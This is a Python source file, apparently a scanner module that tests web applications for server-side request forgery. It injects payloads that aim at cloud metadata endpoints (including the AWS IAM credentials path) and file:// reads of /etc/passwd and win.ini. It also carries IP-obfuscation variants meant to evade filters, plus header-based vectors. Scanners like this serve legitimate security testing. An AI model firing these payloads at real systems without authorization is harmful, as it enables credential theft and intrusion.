import re
from concurrent.futures import ThreadPoolExecutor, as_completed

from webbuddy.sdk import Finding, Module, Option, http, inject

MAX_POSITIONS = 30

PASSWD_SIGNATURE = re.compile(r"root:.*?:0:0:")
WININI_SIGNATURE = re.compile(r"\[fonts\]|\[extensions\]|for 16-bit app support", re.I)
AWS_SIGNATURE = re.compile(r"ami-id|instance-id|instance-type|local-ipv4|iam/security-credentials")

# Obfuscated metadata IPs to evade naive filters
AWS_HOST_VARIANTS = [
    "169.254.169.254",
    "2852039166",
    "0xa9.0xfe.0xa9.0xfe",
    "0251.0376.0251.0376",
    "169.254.169.254.nip.io",
]

# (payload, headers, signature, label)
PROBES = [(f"http://{Host}/latest/meta-data/", None, AWS_SIGNATURE, f"AWS EC2 instance metadata via {Host}")
          for Host in AWS_HOST_VARIANTS] + [
    ("http://169.254.169.254/computeMetadata/v1/", {"Metadata-Flavor": "Google"},
     re.compile(r"computeMetadata|instance/|project/"),
     "GCP compute metadata (169.254.169.254, Metadata-Flavor: Google)"),
    ("http://169.254.169.254/metadata/v1/", None,
     re.compile(r"droplet_id|region|interfaces"),
     "DigitalOcean droplet metadata (169.254.169.254)"),
    ("http://169.254.169.254/metadata/instance?api-version=2021-02-01", {"Metadata": "true"},
     re.compile(r"\"compute\"|azEnvironment"),
     "Azure instance metadata (169.254.169.254, Metadata: true)"),
    ("file:///etc/passwd", None, PASSWD_SIGNATURE, "Local file read via file:// (Linux /etc/passwd)"),
    ("file:///c:/windows/win.ini", None, WININI_SIGNATURE, "Local file read via file:// (Windows win.ini)"),
    ("http://127.0.0.1:22/", None, re.compile(r"SSH-\d\.\d"), "Internal SSH banner via 127.0.0.1:22"),
]

# Headers some apps trust to build an internal request/redirect target
SSRF_HEADERS = ["X-Forwarded-For", "X-Forwarded-Host", "X-Original-URL", "Forwarded"]
HEADER_PROBES = [
    ("http://169.254.169.254/latest/meta-data/", None, AWS_SIGNATURE, "AWS EC2 instance metadata via 169.254.169.254"),
    ("http://169.254.169.254/computeMetadata/v1/", None,
     re.compile(r"computeMetadata|instance/|project/"), "GCP compute metadata (169.254.169.254)"),
    ("http://169.254.169.254/metadata/v1/", None,
     re.compile(r"droplet_id|region|interfaces"), "DigitalOcean droplet metadata (169.254.169.254)"),
    ("file:///etc/passwd", None, PASSWD_SIGNATURE, "Local file read via file:// (Linux /etc/passwd)"),
]


@Module(dependencies=["parameter-discovery"],
        description="Injects cloud-metadata/file:// SSRF payloads into query/body/header positions (incl. IP-obfuscation + header vectors), confirmed via content signatures",
        options=[Option("target", "Test only this URL, bypassing discovered parameters"),
                Option("file", "File of URLs to test, one per line")])
def SsrfCheck(target, context):
    Findings, Seen = [], set()

    # Every position; confirmation is exact
    Positions = inject.PositionsFor(context, ParameterUrls(context, target))[:MAX_POSITIONS]
    Tasks = [(Position, Payload, Headers, Signature, Label)
             for Position in Positions
             for Payload, Headers, Signature, Label in PROBES]

    with ThreadPoolExecutor(max_workers=min(context.concurrency, 20)) as Pool:
        Futures = {Pool.submit(Probe, Position, Payload, Headers, Signature, context.rate): (Position, Label)
                  for Position, Payload, Headers, Signature, Label in Tasks}
        for Future in as_completed(Futures):
            Position, Label = Futures[Future]
            Method, Url = Position.Base()
            Key = (Url.split("?")[0], Position.label)
            if Key in Seen:
                continue
            try:
                Hit = Future.result()
            except Exception:
                continue
            if Hit:
                Seen.add(Key)
                Findings.append(Finding(
                    f"Server-Side Request Forgery: {Position.label}", Url, severity="critical",
                    module="ssrf-check", evidence=f"{Label}. Response matched confirmation signature."))

    Findings += CheckHeaders(target, context)
    return Findings


def CheckHeaders(target, context):
    Url = target if target.startswith("http") else f"https://{target}"
    Findings, Seen = [], set()
    with ThreadPoolExecutor(max_workers=min(context.concurrency, 20)) as Pool:
        Futures = {}
        for HeaderName in SSRF_HEADERS:
            for Payload, Header, Signature, Label in HEADER_PROBES:
                Futures[Pool.submit(ProbeHeader, Url, HeaderName, Payload, Signature, context.rate)] = (HeaderName, Label)
        for Future in as_completed(Futures):
            HeaderName, Label = Futures[Future]
            if HeaderName in Seen:
                continue
            try:
                Hit = Future.result()
            except Exception:
                continue
            if Hit:
                Seen.add(HeaderName)
                Findings.append(Finding(
                    f"Server-Side Request Forgery via {HeaderName} header", Url, severity="critical",
                    module="ssrf-check",
                    evidence=f"{Label}. Setting {HeaderName}: {Hit!r} made the server fetch/reflect it -- "
                             f"response matched confirmation signature."))
    return Findings


def ProbeHeader(url, headerName, payloadHost, signature, rate):
    Value = payloadHost.split("://", 1)[-1] if "://" in payloadHost else payloadHost
    Response = http.Get(url, headers={headerName: Value}, timeout=8, rate=rate)
    if Response.status and signature.search(Response.text):
        return Value
    return None


def Probe(position, payload, headers, signature, rate):
    Response = position.Send(http, payload, timeout=8, rate=rate, headers=headers)
    if Response.status and signature.search(Response.text):
        return True
    return None


def ParameterUrls(context, host):
    Seen, Out = set(), []
    Urls = context.Assets(kind="parameter", source=host) \
        + [Link for Link in context.Assets(kind="url", source=host) if "?" in Link]
    if "?" in host:
        Urls.append(host)
    for Link in Urls:
        if Link not in Seen:
            Seen.add(Link)
            Out.append(Link)
    return Out
